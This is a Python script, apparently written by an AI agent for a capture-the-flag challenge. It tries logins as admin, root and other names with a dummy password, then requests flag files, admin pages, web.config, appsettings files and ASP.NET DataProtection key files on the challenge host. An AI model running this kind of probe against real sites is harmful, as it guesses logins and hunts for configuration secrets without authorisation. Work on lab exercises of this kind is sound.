#!/usr/bin/env python3
from http.cookiejar import CookieJar
from urllib.parse import urlencode, urljoin
from urllib.request import Request, build_opener, HTTPCookieProcessor
from urllib.error import HTTPError, URLError

BASE = "http://cfddacd1a5e84b70b8b04d12aebd44290.chal2.teagod.tech:8002/"
PATHS = [
    "secret",
    "secrets",
    "flag",
    "flag.txt",
    "Flags",
    "Flag",
    "admin",
    "Admin",
    "dashboard",
    "Account/Login",
    "Account/Logout",
    "Home/Index",
    "Home/Privacy",
    "Privacy",
    "_framework/blazor.boot.json",
    "appsettings.json",
    "appsettings.Development.json",
    "web.config",
    "Program.cs",
    "Startup.cs",
    "Login.cshtml",
    "Pages/Login.cshtml",
    "Views/Home/Index.cshtml",
    "DataProtection-Keys/",
    "DataProtection-Keys/key.xml",
    ".aspnet/DataProtection-Keys/",
    ".aspnet/DataProtection-Keys/key.xml",
    "keys/",
    "key.xml",
    "css/style.css",
]
USERS = ["victim", "admin", "administrator", "root", "flag", "NHNC"]


def fetch(opener, path, data=None, method=None, headers=None):
    url = urljoin(BASE, path)
    body = None if data is None else urlencode(data).encode()
    hdrs = {"User-Agent": "codex-ctf-aspnet-probe/1.0"}
    if headers:
        hdrs.update(headers)
    req = Request(url, data=body, headers=hdrs, method=method)
    try:
        with opener.open(req, timeout=8) as resp:
            return resp.geturl(), resp.status, dict(resp.headers), resp.read(200_000)
    except HTTPError as e:
        return e.geturl(), e.code, dict(e.headers), e.read(50_000)
    except URLError as e:
        return url, "ERR", {}, str(e).encode()


def short(body):
    text = body.decode("utf-8", "replace").replace("\n", "\\n")
    return text[:240]


def main():
    for user in USERS:
        opener = build_opener(HTTPCookieProcessor(CookieJar()))
        final, status, headers, body = fetch(opener, "login", {"username": user, "password": "x"})
        print(f"\nLOGIN user={user!r} status={status} final={final} body={short(body)}")
        for path in PATHS:
            final, status, headers, body = fetch(opener, path)
            if status != 404 or len(body) > 0:
                print(f"{user:13s} GET /{path:35s} status={status} len={len(body):6d} ctype={headers.get('Content-Type','')!r} sample={short(body)}")


if __name__ == "__main__":
    main()
